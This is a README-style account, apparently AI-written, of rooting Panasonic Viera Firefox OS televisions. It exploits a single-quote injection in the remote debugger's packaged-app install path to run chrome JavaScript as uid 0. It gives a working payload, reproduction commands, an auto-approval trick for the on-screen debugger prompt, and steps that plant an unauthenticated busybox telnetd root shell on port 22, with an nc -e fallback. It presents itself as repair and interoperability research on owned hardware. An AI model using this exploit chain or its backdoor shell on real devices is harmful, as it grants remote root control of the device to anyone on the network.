# Panasonic Viera with Firefox OS — root access

Work on the TV Panasonic TX-55EXW584(b2g 2.1 / Gecko 34.0, firmware release 3.242). This is the canonical, reproducible account of
how root was obtained and how to reproduce it. Created by AI

> ⚠️ **What this repo is and isn't.** This is *method and tooling only*. It does **not** contain
> Panasonic firmware, Panasonic binaries, decrypted Panasonic UI source, or extracted keys.
> Those are Panasonic's copyrighted material and/or content-protection keys — run the tools on
> hardware **you own** to produce them locally.For authorised research / interoperability / repair on your own device.

## Result

Two things were verified on 2026-11-24:

1. **Root code execution (one‑shot).** A chrome‑privileged frame‑script injection through the
   remote‑debugger `webappsActor` runs attacker JS inside the b2g content process, which is
   **uid 0**. Proof: that JS wrote `/tmp/rootproof` = `ROOT-OK`.
2. **Interactive root JS shell.** The same injection is turned into a persistent chrome‑JS
   eval channel driven over the debugger console — no network listener. Proof:
   `stage2_ok: {"ok":true}`, `1+1 -> 2`, and `ls('/apps_nv/b2g/profile')` returned the live
   profile directory as root.

This is local (driven over the already‑approved debugger on TCP 52222). It needs no
signature and no `pana-ext`. It is not reachable from a malicious web page.

## Target facts that make it root

- The b2g **content process runs as uid 0** (its own sockets show `uid 0` in
  `/proc/net/tcp`). The parent is `/usr/local/b2g/b2g -P 2000 -profile /usr/local/b2g/profile`,
  PID 178, uid 0, full capabilities.
- Therefore any chrome/native execution in the app process is root — no separate
  privilege‑escalation step is needed.

## Why the exploit works

The debugger's `WebappsActor`
(`/usr/local/b2g/modules/devtools/server/actors/webapps.js`) runs in the b2g parent (uid 0)
and implements the **packaged‑app install** path. After installing it injects a *chrome*
frame script into every open app whose `mozapp` attribute equals the installed app's
`manifestURL`:

```js
let installDir = DOMApplicationRegistry._getAppDir(id);
// ... extract manifest.webapp, move application.zip ...
let jar = installDir.clone(); jar.append("application.zip");
let FlushFrameScript = function (path) { /* chrome code */ };
for each (let frame in self._appFrames()) {
  if (frame.getAttribute("mozapp") == manifestURL) {
    let mm = frame.QueryInterface(Ci.nsIFrameLoaderOwner).frameLoader.messageManager;
    mm.loadFrameScript("data:," + encodeURIComponent(
        "(" + FlushFrameScript.toString() + ")" + "('" + jar.path + "')"), false);
  }
}
```

`id` is the caller‑supplied `appId` (unless the manifest sets `origin`), and
`manifestURL = "app://" + id + "/manifest.webapp"`. `jar.path` is
`_getAppDir(id).path + "/application.zip"`. If `id` contains a single quote, the
`('" + jar.path + "')` literal breaks out and arbitrary JS is injected as the frame script.
Frame scripts run with `Components` available — i.e. chrome privileges, in the uid‑0 process.
`encodeURIComponent` leaves `'`, `(`, `)` unescaped, so the breakout survives the `data:` URL.

## Preconditions

- **Debugger enabled on the TV.** Persistent on this set: tvstore `remoteDebugger=true` and
  `devtools.debugger.remote-enabled=true`, `devtools.debugger.remote-port=52222` in
  `/usr/local/b2g/profile/prefs.js` and `/apps_nv/b2g/profile/prefs.js`. (The on‑screen way to
  enable it is Menu → Help → About Firefox OS → hold RED 10 s → Devtools = On.)
- **A persistent bridge** to `TV:52222` (each new RDP connection needs an on‑TV
  approval; the bridge keeps one approved connection).
- The packaged‑install path only blocks `devtools.apps.forbidden-permissions`
  (`embed-apps,engineering-mode,embed-widgets`) and `pana-ext` while the certified gate is on.
  A plain `"type":"web"` package passes.

## Proper reproduction — step by step

All scripts live in `live-tools/`. They are written to run from `/tmp` (they do
`sys.path.insert(0,'/tmp')` and import `bridge_client`), so copy them there first.

### 0. Start the debugger bridge

```bash
cp live-tools/rdp.py live-tools/rdp_bridge.py live-tools/bridge_client.py \
   live-tools/rr.py live-tools/stage2_bridge.js live-tools/go8.py /tmp/
cd /tmp && AUTO_OK=1 nohup python3 -I /tmp/rdp_bridge.py >/tmp/rdp_bridge.out 2>&1 &
# expect: /tmp/rdp_bridge.sock exists; ping works:
python3 -I -c "import sys;sys.path.insert(0,'/tmp');from bridge_client import req;print(req({'op':'ping'}))"
```

The bridge auto‑approves the on‑TV prompt with NRC `X_SendKey` = `NRC_ENTER-ONOFF`
(see “Approval‑key bug” below). If the TV was asleep or the dialog didn’t appear, start the
bridge again while the TV is on and showing a normal screen.

### 1. Run the root shell

```bash
python3 -I /tmp/go8.py
```

Expected output:

```
P 36 AID 48
hosted [{"appId": "hwNNNNN", ...}]
frame conn3.childN/tab1 url about:blank
set __cmd: 35xx
inject [...]
stage2_ok: {"ok":true} | data:...
1+1 -> 2
info0 ->
hostname -> <…>            (or ERR if the file is absent)
profile -> settings.json extensions user.js prefs.js cache2 ...
root#
```

`stage2_ok: {"ok":true}` and `1+1 -> 2` mean the chrome bridge is live in the uid‑0 process.
`profile -> …` is a real root `ls` of `/apps_nv/b2g/profile`.

### 2. Use the shell

Run `go8.py` in a real terminal, then type chrome JS at `root#` (helpers are preloaded):

| call | effect |
| --- | --- |
| `info0()` | `Name/Pid/Uid` of the process (empty for size‑0 `/proc` files, see note) |
| `rd(path)` | read a regular file (string) |
| `wr(path, str)` / `ap(path, str)` | write / append a file |
| `ls(dir)` | newline‑joined directory listing |
| `rm(path)` | remove a file |
| `spawn(path, [args])` | run a native binary (no output capture) |
| anything | full chrome JS: `C`, `Ci`, `S`, `Components`, `content` |

Examples: `ls('/apps_nv/b2g/profile/webapps')`, `rd('/apps_nv/b2g/profile/prefs.js')`,
`wr('/tmp/hi','ok')`, `spawn('/usr/local/bin/tvsh',[])`.

Note: `rd()` uses `NetUtil.readInputStreamToString`, which returns empty for size‑0 `/proc`
files (`/proc/self/status`, `/proc/mounts`). Read those with the separate root‑read helper
`rr.py` (runs as the b2g parent, uid 0).

## How the delivery works (and why it is done this way)

Diagnostics showed the frame‑script sandbox exposes `Components`, `Components.Constructor`,
`Components.classes`, and `content`, but **every network path is blocked from it**:
`loadSubScript('app://…')`, `loadSubScript('http://…')`, a chrome `XMLHttpRequest`, and
`NetUtil.asyncFetch` all failed to fetch — the target HTTP server never saw a request from
the TV. `app://` pages also load as `about:blank`, so a packaged page cannot carry the stage.

The workaround is to pass the stage as a **string** and eval it, in three moves:

1. Create a hosted app frame with a unique origin and
   `AID = "');eval(content.wrappedJSObject.__cmd);('@<host>"`,
   `manifestURL = "app://" + AID + "/manifest.webapp"`. Launch it (hosted frames are
   reliable); fetch its console actor with `getAppActor`.
2. Through that console, set `window.__cmd = <entire bridge source>`. This is a long string
   with no 255‑byte limit — it is only stored in the page window.
3. Do the packaged install with the same `appId = AID`. `installPackagedApp` injects
   `(FlushFrameScript)('jar.path');eval(content.wrappedJSObject.__cmd);('…')`; the tiny
   payload `eval(content.wrappedJSObject.__cmd)` runs the bridge with chrome privileges in the
   uid‑0 process (it works even though the frame document is `about:blank`).

The bridge (`stage2_bridge.js`) installs an `nsITimer` poller on the content window: the
console writes `window.__rq`/`__rc`, the chrome poller evals it and writes `window.__rs`/`__rr`.
That is the interactive shell loop.

## One‑shot payloads (no persistent shell)

When you only need to run one root action, `live-tools/root_exec.py` performs the same
injection with a short (`<=255`‑byte) payload. Verified payload that wrote `/tmp/rootproof`
(`ROOT-OK`):

```js
var C=Components,S=String.fromCharCode(47),
O=C.utils.import('resource:'+S+S+'gre'+S+'modules'+S+'osfile.jsm').OS;
O.File.writeAtomic(S+'tmp'+S+'rootproof',new TextEncoder().encode('ROOT-OK'));
```

Payload constraints (enforced by `root_exec.py`):

- `_getAppDir` → `FileUtils.getDir` appends `appId` as **one** path component and rejects
  any `/` in it (`NS_ERROR_FILE_UNRECOGNIZED_PATH`). Build slashes with
  `String.fromCharCode(47)`.
- `len("');" + CODE + ";('@" + host) <= 255` (filesystem `NAME_MAX`).
- Avoid `[` `]` (they break URL parsing of the userinfo/host — use
  `Components.Constructor(...)` instead of `Components.classes[...]`), and avoid `"`, `{`,
  `}`, `<`, `>`, `\`.
- Single quotes, parentheses, semicolons, commas, `+`, `=`, `.`, `@`, `:` are fine; spaces in
  the userinfo are tolerated.

## Approval‑key bug (why the bridge needed fixing)

The debugger holds a connection until the on‑TV dialog is accepted. The correct NRC key is
`NRC_ENTER-ONOFF`.

- `NRC_OK` / `NRC_HOME` (no suffix) → UPnP error 402 “Invalid args”.
- `NRC_OK-ONOFF` → HTTP 200 but silently ignored (not the OK key); it leaves the dialog open
  and every later connection is rejected (one prompt at a time).
- Working: connect to 52222, then POST to `http://TV:55000/nrc/control_0` with `X_SendKey` /
  `NRC_ENTER-ONOFF`; the greeting arrives
  (`{"from":"root","applicationType":"operating-system",...}`).

`live-tools/rdp_bridge.py` auto‑approves with `NRC_ENTER-ONOFF`.

## Verified evidence

- `/tmp/rootproof` = `ROOT-OK` (one‑shot payload, uid‑0 write).
- `stage2_ok: {"ok":true}`, `1+1 -> 2`, and `ls('/apps_nv/b2g/profile')` →
  `settings.json extensions user.js defaults complete .parentlock lock compatibility.ini
  startupCache prefs.js cache2 permissions…`.
- Content process uid 0 confirmed independently via the app socket's `uid` column in
  `/proc/net/tcp`.

## Also confirmed on

### TX-49EX600EA (2017 EX600 series)

Verified 2026-12-09 with the unmodified `live-tools/` scripts; only the TV address was changed.

- Platform reported by the debugger `deviceActor.getDescription`: B2G 2.1.0.0, Gecko 34.0,
  user agent `Mozilla/5.0 (FreeBSD; Viera; rv:34.0) Gecko/20100101 Firefox/34.0`.
- Devtools menu path is the same: MENU → Help → About Firefox OS → hold RED 10 s → Devtools On.
- `rdp_bridge.py` with `AUTO_OK=1` connected, `root_exec.py` with the default payload wrote
  `/tmp/rootproof` = `ROOT-OK`, and `rr.py` read it back. `rr.py /proc/self/status` showed
  `Name: b2g`, `Uid: 0 0 0 0`.

Two things that cost time on this set:

- **Power-cycle after enabling Devtools.** Right after switching it on, port 52222 accepted
  TCP and closed it immediately (0 bytes, no greeting). A full power off/on fixed it.
- **Don't probe 52222 with plain connects** (`nc`, `/dev/tcp`, port scanners). Each connect
  raises an approval prompt, and while one is pending every new connection is closed at once.
  Start the bridge directly instead.

## Environment facts

- Mounts: `/` ro ext4; `/tmp` tmpfs rw; `/apps_nv` (`/dev/mmcblk0p16`) rw; `/work`, `/nv`,
  `/si`, `/vcbnr`, `/transient`, `/dwld`, `/platinum_nv`, `/ajaxce`, `/aks`, `/edata` rw;
  `/data` ro.
- `/etc/passwd`: `root:*`, `stb:*`, `target:*` (uid 0, locked); `exapl:2000`,
  `remote:3000`, `acr:4000`.
- b2g parent maps the system app zips (`pana-dashboard` role system, `smart-system`,
  `keyboard`, `app-deck`, `smart-home`); they run **in‑process** in the uid‑0 parent and are
  **not** debuggable frames (`getAppActor` → `appNotFound`).
- No `/bin/sh`, `/bin/bash`, `/bin/busybox`, `nc`, `telnetd`, `python`, `perl`.
  `/usr/local/bin/mini_sh` is an slisp/Lisp REPL, not a POSIX shell.
- CPU: ARMv7 (Cortex‑A53, `0xd03`), 32‑bit EABI5.
- `DeviceStorage` custom areas (`apps_nv`, `tmp`, …) are unregistered; only `sdcard` works,
  even for a correctly installed privileged app.

## What did NOT work (save time)

- NRC `NRC_OK-ONOFF` / `NRC_OK` / `NRC_HOME` (invalid/ignored; use `NRC_ENTER-ONOFF`).
- `appId` containing `/` → `NS_ERROR_FILE_UNRECOGNIZED_PATH`.
- Payload containing `[` / `]` → `newURI(manifestURL)` fails; no frame, no injection.
- Reusing the same hosted `origin` across attempts → frame creation becomes unreliable.
- **Second‑stage delivery over the network** from the frame script: `loadSubScript('app://')`,
  `loadSubScript('http://')`, chrome `XMLHttpRequest`, and `NetUtil.asyncFetch` all failed to
  fetch (server never saw the TV). The sandbox's network principal is restricted.
- `app://` pages load as `about:blank`, so a packaged page cannot carry the stage.
- The single‑app inert‑page design (`<script type="text/plain" id="s">stage</script>` +
  `eval(content.document.getElementById('s').textContent)`) depends on the app's `index.html`
  being served; launches of the weird‑origin app were flaky, so it was abandoned.
- DeviceStorage write to `/apps_nv` (custom storage areas unregistered).
- `mozTV.record()` (DVB only), profile‑name injection, `asrd` exec — no usable path found.

## POSIX shell on TCP 22 (verified)

A busybox `ash` root shell is listening on TCP 22 via `telnetd` (PTY). Verified prompt:

```
BusyBox v1.37.0 (Debian 1:1.37.0-6+b9) built-in shell (ash)
/ # id
uid=0(root) gid=0(root) groups=0(root)
/ # uname -a
Linux target1 3.10.79 #1 SMP PREEMPT Sat Jun 3 23:19:15 JST 2023 armv7l GNU/Linux
```

### Busybox used

- Debian `busybox-static_1.37.0-6+b9_armhf.deb` → `/usr/bin/busybox`;
  `ELF 32-bit LSB, ARM, EABI5, statically linked` (no `INTERP`).
- SHA-256 `0a58280553462be5d8064f510a8abceef2610fb549d82f52027bcfc9cbdf9d1d`.
- Applets present include `sh/ash, ls, cat, id, grep, kill, mkdir, mount, ps, nc, telnetd`;
  `tcpsvd`/`udpsvd` are **not** in this build.

### Deployment

1. Upload the busybox bytes with the debugger's `uploadPackage`/`chunk`/`done`; the parent
   (root) writes them to `/tmp/file-upload/package-N.zip` (name irrelevant).
2. Through the root JS shell, find that file by exact size, copy it to `/tmp/busybox` and
   `/tmp/sh`, and `chmod 0755` via `nsIFile.permissions` (works on this build).
3. `mkdir /tmp/bin && busybox --install -s /tmp/bin` → applet symlinks.
4. Write `/tmp/login` and chmod 0755:
   ```
   #!/tmp/sh
   PATH=/tmp/bin:/usr/local/bin:/usr/bin:/bin
   export PATH
   exec /tmp/sh -i
   ```
   then `mkdir -p /dev/pts; mount -t devpts devpts /dev/pts`.
5. `busybox telnetd -p 22 -l /tmp/login` (persistent, PTY). Fallback:
   `busybox nc -lk -p 22 -e /tmp/login`.

Scripts: `live-tools/posix_shell.py` (upload + `chmod` + first listener) and
`live-tools/posix_finish2.py` (applets, login wrapper, persistent `telnetd`, verification).


### Caveats

- **Unauthenticated root, LAN-wide.** Anyone on the network gets uid 0. Restrict it
  (dropbear/SSH with key auth, bind to one source, or firewall 22).
- **Volatile:** busybox, `/tmp/bin`, `/tmp/login` are on `tmpfs`; after reboot they are gone
  and `telnetd` is not restarted. For persistence, put busybox and a start script on a rw
  partition (`/apps_nv`, `/work`, …) and add a boot hook.

## Tooling

**Verified / required**

- `live-tools/rdp.py`, `live-tools/bridge_client.py` — RDP framing + the local socket client.
- `live-tools/rdp_bridge.py` — persistent bridge, auto‑approve with `NRC_ENTER-ONOFF`.
- `live-tools/go8.py` — sets up the frame/bridge and gives the interactive `root#` shell.
- `live-tools/stage2_bridge.js` — the chrome bridge source (rd/wr/ap/ls/rm/spawn/info0).
- `live-tools/posix_shell.py` + `live-tools/posix_finish2.py` — upload the static ARMv7
  busybox and start the root POSIX shell on TCP 22.
- `live-tools/root_exec.py` — verified one‑shot payload runner.
- `live-tools/rr.py` (reusable) / `live-tools/readroot.py` (batch) — root file read as the
  b2g parent, uid 0 (also the way to read size‑0 `/proc` files).

Run the Python helpers with `python3 -I` after copying them to `/tmp`.

## Leftover state / cleanup

Testing installed a number of probe/exploit apps in the registry and created two user
profiles. Remove them when convenient:

- Apps: `webappsActor.getAll`, then `webappsActor.uninstall` on entries whose `id` starts
  with `hz`, `pwnhost`, `ldrhost`, `mkhost`, `ph`, `rd`, `hdiag3`, or whose `manifestURL`
  contains `__cmd` / `loadSubScript`.
- Profiles: `navigator.panaUserProfile.deleteProfile("1")` and `("2")` (the two test users).

## Remaining options

- **POSIX shell:** delivered — static Debian armhf busybox 1.37.0 running as root, `telnetd`
  on TCP 22 (see “POSIX shell on TCP 22”). It is unauthenticated and LAN-wide; `/tmp` is
  volatile so it does not survive a reboot. For a hardened/persistent setup: use dropbear
  (SSH) with key auth and place busybox + a start script on a rw partition with a boot hook.

